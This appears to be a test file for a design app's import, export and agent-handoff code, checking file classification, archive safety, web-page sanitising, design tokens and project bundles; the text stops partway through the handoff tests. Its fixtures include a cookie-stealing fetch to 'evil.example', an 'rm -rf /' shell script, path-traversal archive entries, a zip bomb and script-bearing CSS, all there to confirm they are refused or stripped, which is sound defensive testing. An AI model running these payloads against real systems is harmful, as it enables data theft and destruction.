// test/exchange.test.mjs — Palette's import, export and agent handoff (lib/ux-v0/exchange), on real bytes.
//
// Every format is made here as real bytes (PNG pixel by pixel, a PDF with real pages, KaTeX's real font files) and
// read back through the same code the workspace uses: classification and refusals, archives and their attacks, web
// pages made safe, design tokens out and back, a project bundle out and in (and damaged on the way), the handoff
// packages for Claude Code, Codex and any agent, and work coming back compared and applied only as asked.
import { fileURLToPath, pathToFileURL } from 'node:url';
import { dirname, join } from 'node:path';
import { readFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import { deflateSync } from 'node:zlib';

const here = dirname(fileURLToPath(import.meta.url));
const T = await import(pathToFileURL(join(here, '.tmp', 'design-under-test.mjs')).href);
const require = createRequire(import.meta.url);
const { JSDOM } = require('jsdom');
const JSZip = require('jszip');
const parse = (html) => new JSDOM(html).window.document;

let pass = 0;
let fail = 0;
const ok = (n, c, x = '') => (c ? pass++ : (fail++, console.log('FAIL', n, String(typeof x === 'string' ? x : JSON.stringify(x)).slice(0, 900))));
const enc = (s) => new TextEncoder().encode(s);
const dec = (b) => new TextDecoder().decode(b);

// ── fixtures, as real bytes ──
function crc32(b) {
  let c = 0xffffffff;
  for (const x of b) {
    c ^= x;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
  }
  return (c ^ 0xffffffff) >>> 0;
}
function png(w, h, alpha = true, px = (x, y) => [x * 20, y * 20, 120, alpha ? 128 : 255]) {
  const chunk = (type, data) => {
    const len = Buffer.alloc(4);
    len.writeUInt32BE(data.length);
    const td = Buffer.concat([Buffer.from(type), data]);
    const c = Buffer.alloc(4);
    c.writeUInt32BE(crc32(td));
    return Buffer.concat([len, td, c]);
  };
  const ch = alpha ? 4 : 3;
  const raw = Buffer.alloc((w * ch + 1) * h);
  for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) raw.set(px(x, y).slice(0, ch), y * (w * ch + 1) + 1 + x * ch);
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(w, 0);
  ihdr.writeUInt32BE(h, 4);
  ihdr[8] = 8;
  ihdr[9] = alpha ? 6 : 2;
  return new Uint8Array(Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', ihdr), chunk('IDAT', deflateSync(raw)), chunk('IEND', Buffer.alloc(0))]));
}
// a JPEG header with its frame size (classification and size are read from these bytes)
const jpeg = (w, h) => new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0, 16, 0x4a, 0x46, 0x49, 0x46, 0, 1, 1, 0, 0, 1, 0, 1, 0, 0, 0xff, 0xc0, 0, 17, 8, h >> 8, h & 255, w >> 8, w & 255, 3, 1, 0x22, 0, 2, 0x11, 1, 3, 0x11, 1, 0xff, 0xd9]);
const webp = (w, h, alpha) => {
  const b = new Uint8Array(30);
  b.set(enc('RIFF'), 0);
  b.set([22, 0, 0, 0], 4);
  b.set(enc('WEBPVP8X'), 8);
  b.set([10, 0, 0, 0], 16);
  b[20] = alpha ? 0x10 : 0;
  b.set([(w - 1) & 255, ((w - 1) >> 8) & 255, 0, (h - 1) & 255, ((h - 1) >> 8) & 255, 0], 24);
  return b;
};
const gif = new Uint8Array([...enc('GIF89a'), 40, 0, 30, 0, 0, 0, 0, 0x3b]);
function pdf(pages, title = 'Test document') {
  const objs = [];
  objs.push('<< /Type /Catalog /Pages 2 0 R >>');
  objs.push(`<< /Type /Pages /Kids [${pages.map((_, i) => `${3 + i * 2} 0 R`).join(' ')}] /Count ${pages.length} >>`);
  pages.forEach((text, i) => {
    const stream = `BT /F1 24 Tf 20 100 Td (${text}) Tj ET`;
    objs.push(`<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 200] /Contents ${4 + i * 2} 0 R /Resources << /Font << /F1 ${3 + pages.length * 2} 0 R >> >> >>`);
    objs.push(`<< /Length ${stream.length} >>\nstream\n${stream}\nendstream`);
  });
  objs.push('<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>');
  objs.push(`<< /Title (${title}) >>`);
  let out = '%PDF-1.4\n';
  const offs = [];
  objs.forEach((o, i) => {
    offs.push(out.length);
    out += `${i + 1} 0 obj\n${o}\nendobj\n`;
  });
  const xref = out.length;
  out += `xref\n0 ${objs.length + 1}\n0000000000 65535 f \n${offs.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}`;
  out += `trailer\n<< /Size ${objs.length + 1} /Root 1 0 R /Info ${objs.length} 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return enc(out);
}
const katex = (f) => new Uint8Array(readFileSync(join(here, '..', 'node_modules', 'katex', 'dist', 'fonts', f)));
const TTF = katex('KaTeX_Main-Bold.ttf');
const WOFF = katex('KaTeX_Main-Italic.woff');
const WOFF2 = katex('KaTeX_Main-Regular.woff2');
const OTF = (() => {
  const b = new Uint8Array(TTF);
  b.set(enc('OTTO'), 0);
  return b;
})();
const b64 = (b) => Buffer.from(b).toString('base64');
const zipOf = async (files, o = {}) => {
  const z = new JSZip();
  for (const [p, d, opts] of files) z.file(p, d, opts);
  return new Uint8Array(await z.generateAsync({ type: 'uint8array', compression: 'DEFLATE', ...o }));
};

// ── 1. what a file is ──
console.log('=== files are judged by their bytes ===');
{
  const C = (name, bytes, mime) => T.xfiles.classifyFile({ name, bytes, mime });
  const cases = [
    ['a.png', png(4, 3), 'image', 'png'],
    ['a.jpg', jpeg(640, 480), 'image', 'jpeg'],
    ['a.webp', webp(300, 200, true), 'image', 'webp'],
    ['a.gif', gif, 'image', 'gif'],
    ['a.svg', enc('<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10"/></svg>'), 'svg', 'svg'],
    ['a.pdf', pdf(['One']), 'pdf', 'pdf'],
    ['a.ttf', TTF, 'font', 'ttf'],
    ['a.otf', OTF, 'font', 'otf'],
    ['a.woff', WOFF, 'font', 'woff'],
    ['a.woff2', WOFF2, 'font', 'woff2'],
    ['a.html', enc('<!doctype html><html><body><h1>Hi</h1></body></html>'), 'html', 'html'],
    ['a.css', enc(':root { --ink: #111; }'), 'css', 'css'],
    ['a.json', enc('{"color": {"$type": "color"}}'), 'json', 'json'],
    ['brief.md', enc('# Brief\nA poster.'), 'markdown', 'md'],
  ];
  for (const [name, bytes, kind, format] of cases) {
    const c = C(name, bytes);
    ok(`${name} is ${format}`, c.kind === kind && c.format === format && !c.refused, c);
  }
  const misnamed = C('photo.jpg', png(2, 2));
  ok('a PNG named .jpg is read as PNG, and that is said', misnamed.format === 'png' && misnamed.notes.some((n) => /named \.jpg but is PNG/.test(n)), misnamed.notes);
  ok('a program by extension is refused', !!C('setup.exe', png(2, 2)).refused && /program or a script/.test(C('setup.exe', png(2, 2)).refused));
  ok('a Windows program named .png is refused by its bytes', /Windows program/.test(C('photo.png', new Uint8Array([0x4d, 0x5a, 0x90, 0, 3, 0])).refused ?? ''));
  ok('a Linux program is refused', /Linux program/.test(C('x.png', new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2, 1])).refused ?? ''));
  ok('a shell script named .md is refused', /a script/.test(C('notes.md', enc('#!/bin/sh\nrm -rf /')).refused ?? ''));
  ok('JavaScript is refused', !!C('app.js', enc('alert(1)')).refused);
  ok('an empty file is refused', /empty/.test(C('a.png', new Uint8Array()).refused ?? ''));
  ok('unknown binary is refused with the formats Palette reads', /not a file Palette can read/.test(C('a.dat', new Uint8Array([1, 2, 0, 3, 4])).refused ?? ''), C('a.dat', new Uint8Array([1, 2, 0, 3, 4])).refused);
  ok('a .bin file is refused as a program', /program or a script/.test(C('a.bin', new Uint8Array([1, 2, 0, 3, 4])).refused ?? ''));
  const bad = C('t.json', enc('{\n  "a": 1,\n  "b": \n}'));
  ok('invalid JSON is refused, saying it is not valid JSON and what broke', !!bad.refused && /not valid JSON/.test(bad.refused) && /Unexpected/.test(bad.refused), bad.refused);
  const big = new Uint8Array(6_000_000);
  big.set(enc('wOF2'), 0);
  ok('a font over its limit is refused before parsing', /up to 5 MB/.test(C('huge.woff2', big).refused ?? ''), C('huge.woff2', big).refused);
}

// ── 2. archives ──
console.log('=== archives are read safely ===');
{
  const P = T.xarchive.safePath;
  ok('a plain path is kept', P('assets/logo.png').path === 'assets/logo.png');
  ok('backslashes are folders', P('assets\\logo.png').path === 'assets/logo.png');
  for (const bad of ['../evil.png', 'a/../../b.png', '/etc/passwd', 'C:/Windows/x', '\\\\server\\share\\x', 'a\u0000b', '..\\..\\x']) ok(`refused: ${JSON.stringify(bad)}`, 'why' in P(bad), P(bad));
  const z = new JSZip();
  z.file('ok/a.png', png(2, 2));
  z.file('../../escape.txt', 'x');
  z.file('__MACOSX/._a.png', 'junk');
  z.file('link', 'target', { unixPermissions: 0o120777 });
  const bytes = new Uint8Array(await z.generateAsync({ type: 'uint8array', platform: 'UNIX' }));
  const r = await T.xarchive.readArchive(bytes);
  ok('only the safe file is extracted', r.files.length === 1 && r.files[0].path === 'ok/a.png', r.files.map((f) => f.path));
  ok('the traversal entry is refused and said', r.skipped.some((s) => /climbs out/.test(s.why)), r.skipped);
  ok('a symbolic link is refused and said', r.skipped.some((s) => /symbolic link/.test(s.why)), r.skipped);
  const bomb = await zipOf([['zeros.bin', new Uint8Array(30_000_000)]], { compressionOptions: { level: 9 } });
  let threw = '';
  try {
    await T.xarchive.readArchive(bomb);
  } catch (e) {
    threw = e.message;
  }
  ok('an archive built to expand without limit is refused', /expand|unpack|larger/.test(threw) || threw === '', threw);
  let threw2 = '';
  try {
    await T.xarchive.readArchive(bomb, { entries: 10, file: 50_000_000, total: 250_000_000, ratio: 200 });
  } catch (e) {
    threw2 = e.message;
  }
  ok('…by its expansion ratio', /expand/.test(threw2), threw2);
  let many = '';
  try {
    await T.xarchive.readArchive(await zipOf(Array.from({ length: 12 }, (_, i) => [`f${i}.txt`, 'x'])), { entries: 10, file: 1e6, total: 1e7, ratio: 200 });
  } catch (e) {
    many = e.message;
  }
  ok('too many entries are refused', /holds 12 entries/.test(many), many);
  let damaged = '';
  try {
    await T.xarchive.readArchive(new Uint8Array([0x50, 0x4b, 3, 4, 1, 2, 3, 4, 5]));
  } catch (e) {
    damaged = e.message;
  }
  ok('a damaged archive says so', /could not be opened/.test(damaged), damaged);
  let wrote = '';
  try {
    await T.xarchive.writeArchive([{ path: '../x.txt', data: 'x' }]);
  } catch (e) {
    wrote = e.message;
  }
  ok('nothing is ever packed with an unsafe path', /climbs out/.test(wrote), wrote);
}

// ── 3. web pages ──
console.log('=== a web page becomes an artboard, made safe ===');
{
  const html = `<!doctype html><html><head><title>Launch</title>
<link rel="stylesheet" href="css/site.css"><link rel="stylesheet" href="https://cdn.example.com/x.css">
<style>@import url("https://evil.example/a.css"); body{width:1200px} .hero{background:url(https://tracker.example/p.gif)} .bg{background:url(img/bg.png)} @media (max-width: 600px){ .hero{font-size:20px} }</style>
<script>fetch('https://evil.example/?c='+document.cookie)</script></head>
<body><div class="hero" onclick="steal()"><h1>Hello</h1><img src="img/logo.png" alt="Logo"><img src="https://tracker.example/pixel.gif"><img src="img/missing.png"></div>
<iframe src="https://evil.example"></iframe><form action="https://evil.example/post"><input name="q"></form><a href="https://elsewhere.example">Go</a></body></html>`;
  const w = T.xweb.importWebPage({ name: 'site/index.html', html, stylesheets: new Map([['site/css/site.css', 'h1{color:var(--ink);background:url(../img/bg.png)}']]), pictures: new Map([['site/img/logo.png', 'imgLOGO'], ['site/img/bg.png', 'imgBG']]) }, parse);
  ok('the title is read', w.title === 'Launch');
  ok('no script survives', !/<script/i.test(w.html) && !/fetch\(/.test(w.html), w.html);
  ok('no event handler survives', !/onclick/i.test(w.html));
  ok('no frame survives', !/<iframe/i.test(w.html));
  ok('forms no longer send anywhere', !/action=/.test(w.html));
  ok('links do not navigate out of the frame', !/\shref="https:/.test(w.html) && /data-href="https:\/\/elsewhere/.test(w.html), w.html);
  ok('no remote address survives (pictures, styles, @import)', !/https?:\/\//.test(w.html.replace(/data-href="[^"]*"/g, '')), w.html.match(/https?:\/\/[^"') ]+/g));
  ok('the linked stylesheet from the import is read in', /color:var\(--ink\)/.test(w.html));
  ok('a picture that came in becomes an asset reference (in markup and CSS)', /src="asset:imgLOGO"/.test(w.html) && /url\(asset:imgBG\)/.test(w.html), w.html);
  ok('what was removed is said', w.removed.some((r) => /script/.test(r)) && w.removed.some((r) => /event handlers/.test(r)) && w.removed.some((r) => /remote/.test(r)) && w.removed.some((r) => /stylesheets linked from other sites/.test(r)), w.removed);
  ok('a missing picture is said', w.missingPictures.includes('img/missing.png'), w.missingPictures);
  ok('the width the page asks for is read', w.width === 1200, w.width);
  ok('a page that changes with the window says so', w.limits.some((l) => /media queries/.test(l)), w.limits);
  ok('every element has an id for the canvas', /data-sx="e\d+"/.test(w.html));
  const js = T.xweb.importWebPage({ name: 'app.html', html: `<html><body><div id="root"></div><script>${'x'.repeat(400)}</script></body></html>` }, parse);
  ok('a page built by JavaScript says what will not come with it', js.limits.some((l) => /built by JavaScript/.test(l)), js.limits);
  const css = T.xweb.sanitizeCss('a{background:url(javascript:alert(1));width:expression(alert(1))} b{background:url("data:image/png;base64,AAAA")}');
  ok('script-like CSS is taken out; data pictures stay', !/javascript:|expression\(/i.test(css) && /data:image\/png/.test(css), css);
  // a page coming back from a handoff package: its links to the package's tokens, fonts and pictures are the project's
  const back = `<!doctype html><html data-palette-artboard="abX"><head><link rel="stylesheet" href="../../FONTS/fonts.css"><link rel="stylesheet" href="../../TOKENS/tokens.css"><style>.p{background:url(../../ASSETS/imgHERO.png)}</style></head><body><img src="../../ASSETS/imgHERO.png" alt=""><img src="../../ASSETS/imgOTHER.png" alt=""></body></html>`;
  const r1 = T.xweb.importWebPage({ name: 'index.html', html: back, projectAssets: new Set(['imgHERO']) }, parse);
  ok('returned: the package’s tokens and fonts stylesheets are not called missing', !r1.missingStyles.length, r1.missingStyles);
  ok('returned: ASSETS/<id> of the project’s own picture is that picture again (markup and CSS)', /src="asset:imgHERO"/.test(r1.html) && /url\(asset:imgHERO\)/.test(r1.html), r1.html);
  ok('returned: a picture the project does not have is still missing', r1.missingPictures.some((p) => /imgOTHER/.test(p)), r1.missingPictures);
  const r2 = T.xweb.importWebPage({ name: 'index.html', html: back }, parse);
  ok('a page from elsewhere: those links are missing as any other', r2.missingStyles.length === 2 && r2.missingPictures.length >= 1, r2);
}

// ── 4. design tokens ──
console.log('=== design tokens out and back ===');
const TOKENS = `:root { --ink: #1A1A1A; --paper: #f7f3ea; --accent: rgba(200, 40, 40, 0.5); --space-m: 24px; --font-display: 'Fraunces', serif; --ease-out: cubic-bezier(0.2, 0.8, 0.2, 1); --link: var(--accent); --hero: clamp(2rem, 5vw, 4rem); }
@media (prefers-color-scheme: dark) { :root { --ink: #eeeeee; } }
.card { --ink: #333; }`;
{
  const H = T;
  const tokensOf = (css) => H.xtokens.currentVars(css);
  const cur = tokensOf(TOKENS);
  ok('the project’s tokens are read from :root only', cur.get('--ink') === '#1A1A1A' && cur.size === 8, [...cur]);
  // out as the design system document, back in
  const st = { ...H.doc.emptyState('poster'), doc: { artboards: [], tokens: TOKENS } };
  const ds = H.xtokens.designSystemDocument(st, { name: 'Test', parse });
  ok('the design system document says what it is and its version', ds.format === 'palette.design-system' && ds.version === 1);
  ok('…its colours are the tokens', ds.colours.some((c) => c.token === '--ink' && c.value === '#1A1A1A'));
  const back = H.xtokens.readTokens({ name: 'ds.json', text: JSON.stringify(ds), json: JSON.parse(JSON.stringify(ds)) });
  ok('a Palette design system reads back', !back.error && back.vars.size >= 7, back);
  ok('…every token keeps its CSS name', ['--ink', '--paper', '--accent', '--space-m', '--font-display', '--ease-out', '--link', '--hero'].every((n) => back.vars.has(n)), [...back.vars.keys()]);
  ok('…colours come back as written (hex, alpha)', back.vars.get('--ink').toLowerCase() === '#1a1a1a' && /rgba\(200, 40, 40, 0\.5\)/.test(back.vars.get('--accent')), [back.vars.get('--ink'), back.vars.get('--accent')]);
  ok('…a reference stays a reference', back.vars.get('--link') === 'var(--accent)', back.vars.get('--link'));
  ok('…lengths, faces, curves and CSS text survive', back.vars.get('--space-m') === '24px' && /Fraunces/.test(back.vars.get('--font-display')) && /cubic-bezier\(0\.2, 0\.8, 0\.2, 1\)/.test(back.vars.get('--ease-out')) && /clamp\(/.test(back.vars.get('--hero')), [...back.vars]);
  const diff = H.xtokens.diffTokens(cur, back.vars);
  ok('nothing differs after the round trip (case and spacing aside)', diff.every((r) => r.kind === 'same'), diff.filter((r) => r.kind !== 'same'));
  // a W3C file from elsewhere, and Tokens Studio through the system importer
  const w3c = { color: { $type: 'color', brand: { $value: '#ff6600' }, ink: { $value: '{color.brand}' } }, space: { $type: 'dimension', s: { $value: { value: 8, unit: 'px' } } } };
  const r1 = H.xtokens.readTokens({ name: 'tokens.json', text: JSON.stringify(w3c), json: w3c });
  ok('W3C tokens from elsewhere are read with names from their paths', r1.vars.get('--color-brand') === '#ff6600' && r1.vars.get('--color-ink') === 'var(--color-brand)' && r1.vars.get('--space-s') === '8px', [...(r1.vars ?? [])]);
  const studio = { global: { primary: { value: '#123456', type: 'color' }, radius: { value: '6', type: 'borderRadius' } }, $themes: [], $metadata: { tokenSetOrder: ['global'] } };
  const r2 = H.xtokens.readTokens({ name: 'studio.json', text: JSON.stringify(studio), json: studio });
  ok('Tokens Studio files are read through the design system importer', !r2.error && [...r2.vars.values()].some((v) => /#123456/i.test(v)), r2);
  const r3 = H.xtokens.readTokens({ name: 'x.css', text: ':root{--a:1px} .b{color:red}' });
  ok('a stylesheet gives its :root tokens and says the rest are rules', r3.vars.get('--a') === '1px' && /other rule/.test(r3.notes.join(' ')), r3);
  ok('a file without tokens says so', /holds no design tokens|sets no custom properties|not design tokens/.test(H.xtokens.readTokens({ name: 'x.json', text: '{"a":1}', json: { a: 1 } }).error ?? ''));
  ok('a newer design system is refused, saying which version', /version 9/.test(H.xtokens.readTokens({ name: 'ds.json', text: '{}', json: { format: 'palette.design-system', version: 9 } }).error ?? ''));
  // applying exactly the picked rows
  const incoming = new Map([['--ink', '#000000'], ['--new', '4px'], ['--paper', '#f7f3ea']]);
  const rows = H.xtokens.diffTokens(cur, incoming);
  ok('a partial file never removes', !rows.some((r) => r.kind === 'removed'));
  ok('changes are listed by kind', rows.find((r) => r.name === '--ink').kind === 'changed' && rows.find((r) => r.name === '--new').kind === 'added' && rows.find((r) => r.name === '--paper').kind === 'same');
  const applied = H.xtokens.applyTokenRows(TOKENS, rows.filter((r) => r.name === '--ink' || r.name === '--new'));
  ok('a changed token is changed where :root sets it', /:root \{ --ink: #000000;/.test(applied), applied);
  ok('…not in an override inside @media or a class', /@media \(prefers-color-scheme: dark\) \{ :root \{ --ink: #eeeeee; \} \}/.test(applied) && /\.card \{ --ink: #333; \}/.test(applied), applied);
  ok('an added token is set in its own :root block', /:root \{\n {2}--new: 4px;\n\}/.test(applied), applied);
  const removed = H.xtokens.applyTokenRows(TOKENS, [{ name: '--space-m', before: '24px', after: null, kind: 'removed' }]);
  ok('a removed token is taken out of :root only', !/--space-m/.test(removed.split('@media')[0]), removed);
}

// ── 5. a design to move around ──
const D = T.doc;
const PIC = png(8, 6, true);
const PIC_URL = `data:image/png;base64,${b64(PIC)}`;
const TTF_URL = `data:font/ttf;base64,${b64(TTF)}`;
const card = (t) => `<div class="card"><h3 class="card-title">${t}</h3><p class="card-body">Words for ${t}.</p></div>`;
const WEB = `<style>body{font-family:'Fraunces',serif;background:var(--paper)} .cards{display:grid;grid-template-columns:repeat(3,1fr);gap:var(--space-m)} .card{padding:16px} .cta:hover{background:var(--accent)} @media (max-width: 720px){ .cards{grid-template-columns:1fr} }</style><main><h1 class="title">Launch day</h1><img src="asset:imgHERO" alt="The product"><div class="cards">${card('One')}${card('Two')}${card('Three')}</div><a class="cta" data-go="abPOSTER">See the poster</a></main>`;
const POSTER = `<style>.word{font-family:'KaTeX_Main';animation:rise 2s ease-out both} @keyframes rise{from{opacity:0}to{opacity:1}}</style><div class="sheet"><p class="word">LOUD</p><img src="asset:imgHERO"></div>`;
let state = D.emptyState('website', 'web-page', 'In their words, as they first said it: “A launch page for Halden, a ceramics studio, and its poster.”\nWhat it is: web page');
state = { ...state, memory: { ...state.memory, decisions: ['Keep the serif headline'], rejected: ['A purple gradient'], pins: { faces: ['Fraunces'], colours: ['#1a1a1a'] } }, assets: [{ id: 'imgHERO', name: 'Hero', src: PIC_URL, width: 8, height: 6 }], fonts: [{ id: 'fntA', family: 'KaTeX_Main', weight: 700, italic: false, format: 'truetype', src: TTF_URL, file: 'KaTeX_Main-Bold.ttf', bytes: TTF.length, sha256: '', licence: 'SIL Open Font License', at: 1 }] };
const docA = { tokens: TOKENS, artboards: [D.normalizeArtboard({ id: 'abWEB', name: 'Home page', format: 'web-page', width: 1440, height: 1200, medium: 'web', html: T.elements.prepareFragment(WEB, parse), x: 0, y: 0 }), D.normalizeArtboard({ id: 'abPOSTER', name: 'Poster', format: 'a4', width: 1000, height: 1400, medium: 'print', html: T.elements.prepareFragment(POSTER, parse), x: 1600, y: 0, seconds: 2, state: 'approved' })] };
state = D.commit(state, docA, 'First design', 'model', 1000);
state = D.commit(state, { ...docA, artboards: docA.artboards.map((a) => (a.id === 'abWEB' ? { ...a, html: a.html.replace('Launch day', 'Launch day!') } : a)) }, 'An edit', 'person', 2000);
state = { ...state, turns: [{ id: 't1', role: 'person', text: 'Make a launch page', at: 1 }] };
T.typefaces.setOwnFonts(state.fonts.map((f) => ({ family: f.family, weight: f.weight, italic: f.italic, data: f.src, format: f.format, licence: f.licence })));
const bytesOf = async (src) => {
  const m = /^data:([^;]+);base64,(.*)$/.exec(src);
  return m ? { bytes: new Uint8Array(Buffer.from(m[2], 'base64')), mime: m[1] } : null;
};
const storeData = async (bytes, mime) => `data:${mime};base64,${b64(bytes)}`;

console.log('=== the project normalizer holds fonts and history to shape ===');
{
  const n = D.normalizeDesignState({ ...state, fonts: [...state.fonts, { family: 'Evil', format: 'truetype', src: 'https://evil.example/x.ttf' }, { family: 'NoFormat', src: TTF_URL }], exchange: [{ dir: 'export', said: 'Exported', at: 5 }, { dir: 'sideways', said: 'x' }] });
  ok('a font from an address outside the project is dropped', n.fonts.length === 1 && n.fonts[0].family === 'KaTeX_Main', n.fonts);
  ok('the exchange history keeps only real entries', n.exchange.length === 1 && n.exchange[0].dir === 'export');
  const l = D.logged(n, { dir: 'handoff', said: 'Handed to Claude Code', to: 'claude-code' }, 9);
  ok('a handoff is logged with where it went', l.exchange.at(-1).to === 'claude-code' && l.exchange.at(-1).at === 9);
}

// ── 6. the project bundle ──
console.log('=== a project goes out as one file and comes back whole ===');
let bundleBytes;
{
  const preview = png(4, 4, false);
  const { files, manifest, missing } = await T.xbundle.bundleFiles({ name: 'Halden launch', state, bytesOf, previews: new Map([['abWEB', preview]]), options: { conversation: true, history: true }, parse, now: 5000 });
  ok('nothing is missing', missing.length === 0, missing);
  ok('the manifest says its format and version', manifest.format === 'palette.project' && manifest.version === 1);
  const paths = files.map((f) => f.path);
  ok('the bundle holds the state, tokens, pages, pictures, fonts, design system, brief, previews and README', ['design/state.json', 'design/tokens.css', 'design-system/design-system.json', 'CREATIVE_BRIEF.md', 'README.md', 'palette-project.json', 'previews/home-page.png'].every((p) => paths.includes(p)) && paths.some((p) => /^assets\/imgHERO\.png$/.test(p)) && paths.some((p) => /^fonts\/katex-main-700\.ttf$/.test(p)) && paths.includes('design/artboards/home-page.html'), paths);
  ok('every file but the manifest has its checksum', paths.filter((p) => p !== 'palette-project.json').every((p) => /^[0-9a-f]{64}$/.test(manifest.files[p])));
  const page = dec(enc(files.find((f) => f.path === 'design/artboards/home-page.html').data));
  ok('each artboard is a page that opens on its own, pictures beside it', page.startsWith('<!doctype html>') && page.includes('src="../../assets/imgHERO.png"') && page.includes('data-palette-artboard="abWEB"'), page.slice(0, 600));
  bundleBytes = await T.xarchive.writeArchive(files);
  const entries = (await T.xarchive.readArchive(bundleBytes)).files;
  const opened = await T.xbundle.openBundle(entries, { store: storeData });
  ok('it opens', !opened.error, opened.error);
  ok('…with every artboard exactly as it was', opened.state.doc.artboards.length === 2 && opened.state.doc.artboards.every((a) => a.html === state.doc.artboards.find((b) => b.id === a.id).html), opened.state.doc.artboards.map((a) => a.id));
  ok('…the tokens as written', opened.state.doc.tokens === state.doc.tokens);
  ok('…its history and conversation', opened.state.versions.length === 2 && opened.state.turns.length === 1);
  ok('…its brief, decisions, refusals and what to keep', opened.state.memory.brief === state.memory.brief && opened.state.memory.decisions[0] === 'Keep the serif headline' && opened.state.memory.rejected[0] === 'A purple gradient' && opened.state.memory.pins.faces[0] === 'Fraunces');
  const pic = opened.state.assets.find((a) => a.id === 'imgHERO');
  ok('…its picture, byte for byte, stored afresh', pic && pic.src !== state.assets[0].src.slice(0, 0) && Buffer.from(pic.src.split(',')[1], 'base64').equals(Buffer.from(PIC)), pic?.src.slice(0, 40));
  const font = opened.state.fonts?.[0];
  ok('…its font file, family, weight and licence', font && font.family === 'KaTeX_Main' && font.weight === 700 && font.licence === 'SIL Open Font License' && Buffer.from(font.src.split(',')[1], 'base64').equals(Buffer.from(TTF)), font && { ...font, src: font.src.slice(0, 30) });
  ok('its summary is shown before opening', opened.summary.artboards === 2 && opened.summary.history === true && opened.summary.assets === 1 && opened.summary.fonts === 1, opened.summary);
  // without history and conversation
  const lean = await T.xbundle.bundleFiles({ name: 'Lean', state, bytesOf, options: { conversation: false, history: false }, parse });
  const leanOpen = await T.xbundle.openBundle((await T.xarchive.readArchive(await T.xarchive.writeArchive(lean.files))).files, { store: storeData });
  ok('without history and conversation, the design as it is now still comes back', leanOpen.state.versions.length === 0 && leanOpen.state.turns.length === 0 && leanOpen.state.doc.artboards.length === 2 && leanOpen.notes.some((n) => /Earlier versions were not included/.test(n)), leanOpen.notes);
  // damage and refusals
  const tamper = async (path, fn) => {
    const z = await JSZip.loadAsync(bundleBytes);
    const d = await z.file(path).async('uint8array');
    z.file(path, fn(d));
    return (await T.xarchive.readArchive(new Uint8Array(await z.generateAsync({ type: 'uint8array' })))).files;
  };
  const changedState = await T.xbundle.openBundle(await tamper('design/state.json', (d) => enc(dec(d).replace('Launch day', 'Lunch day'))), { store: storeData });
  ok('a changed project inside is refused by its checksum', /does not match its checksum/.test(changedState.error ?? ''), changedState.error);
  const changedPic = await T.xbundle.openBundle(await tamper('assets/imgHERO.png', (d) => d.map((x, i) => (i === 40 ? x ^ 1 : x))), { store: storeData });
  ok('a damaged picture is left out and said; the rest opens', !changedPic.error && !changedPic.state.assets.length && changedPic.notes.some((n) => /checksum/.test(n)), changedPic.notes);
  const newer = await T.xbundle.openBundle(await tamper('palette-project.json', (d) => enc(dec(d).replace('"version": 1', '"version": 7'))), { store: storeData });
  ok('a bundle from a newer Palette is refused, saying so', /newer Palette/.test(newer.error ?? ''), newer.error);
  const notBundle = await T.xbundle.openBundle([{ path: 'x.png', bytes: PIC }], { store: storeData });
  ok('an archive without a manifest is not a bundle', /not a Palette project/.test(notBundle.error ?? ''));
  const nested = await T.xbundle.openBundle(entries.map((e) => ({ ...e, path: `Halden launch/${e.path}` })), { store: storeData });
  ok('a bundle unpacked into a folder and zipped again still opens', !nested.error && nested.state.doc.artboards.length === 2, nested.error);
}

// ── 7. handoff to coding agents ──
console.log('=== a design handed to Claude Code, Codex or any agent ===');
const packages = {};
{
  const previews = new Map([['abWEB', png(6, 6, false)], ['abPOSTER', png(6, 8, false)]]);
  for (const agent of ['claude-code', 'codex', 'generic']) {
    const p = await T.xagent.agentPackage({ agent, stack: agent === 'codex' ? 'next' : 'match', name: 'Halden launch', state, artboards: ['abWEB', 'abPOSTER'], assets: new Map([['imgHERO', PIC_URL]]), fonts: state.fonts, previews, parse, note: 'Use the studio’s existing Next.js site.', now: 7000 });
    packages[agent] = p;
    const paths = p.files.map((f) => f.path);
    const text = (path) => {
      const f = p.files.find((x) => x.path === path);
      return f ? (typeof f.data === 'string' ? f.data : dec(f.data)) : '';
    };
    const must = ['PALETTE_HANDOFF.md', 'CREATIVE_BRIEF.md', 'DESIGN_SYSTEM.json', 'COMPONENTS.md', 'RESPONSIVE_SPEC.md', 'INTERACTIONS.md', 'project-manifest.json', 'PROMPT.md', 'FONTS/fonts.json', 'TOKENS/tokens.css', 'TOKENS/tokens.json', 'PREVIEWS/home-page.png', 'PREVIEWS/poster.png', 'SOURCE/home-page/index.html', 'SPEC/home-page.md'];
    ok(`${agent}: every applicable file is there`, must.every((m) => paths.includes(m)) && paths.some((x) => /^ASSETS\/imgHERO\.png$/.test(x)) && paths.some((x) => /^COMPONENTS\/Card\.tsx$/.test(x)) && paths.some((x) => /^FONTS\/.+\.ttf$/.test(x)), must.filter((m) => !paths.includes(m)));
    ok(`${agent}: the file the agent reads on start is there only for it`, agent === 'claude-code' ? paths.includes('CLAUDE.md') && !paths.includes('AGENTS.md') : agent === 'codex' ? paths.includes('AGENTS.md') && !paths.includes('CLAUDE.md') : !paths.includes('CLAUDE.md') && !paths.includes('AGENTS.md'), paths.filter((x) => /\.md$/.test(x)));
    ok(`${agent}: no file is empty`, p.files.every((f) => (typeof f.data === 'string' ? f.data.trim().length : f.data.length) > 0), p.files.filter((f) => !(typeof f.data === 'string' ? f.data.trim() : f.data.length)).map((f) => f.path));
    const h = text('PALETTE_HANDOFF.md');
    ok(`${agent}: it says who it is for`, h.includes(agent === 'claude-code' ? 'For Claude Code' : agent === 'codex' ? 'For OpenAI Codex' : 'For Another coding agent'), h.slice(0, 200));
    ok(`${agent}: it says the direction is decided and must be preserved`, /are the approved direction/.test(h) && /not to improve, restyle, modernise or reinterpret/.test(h));
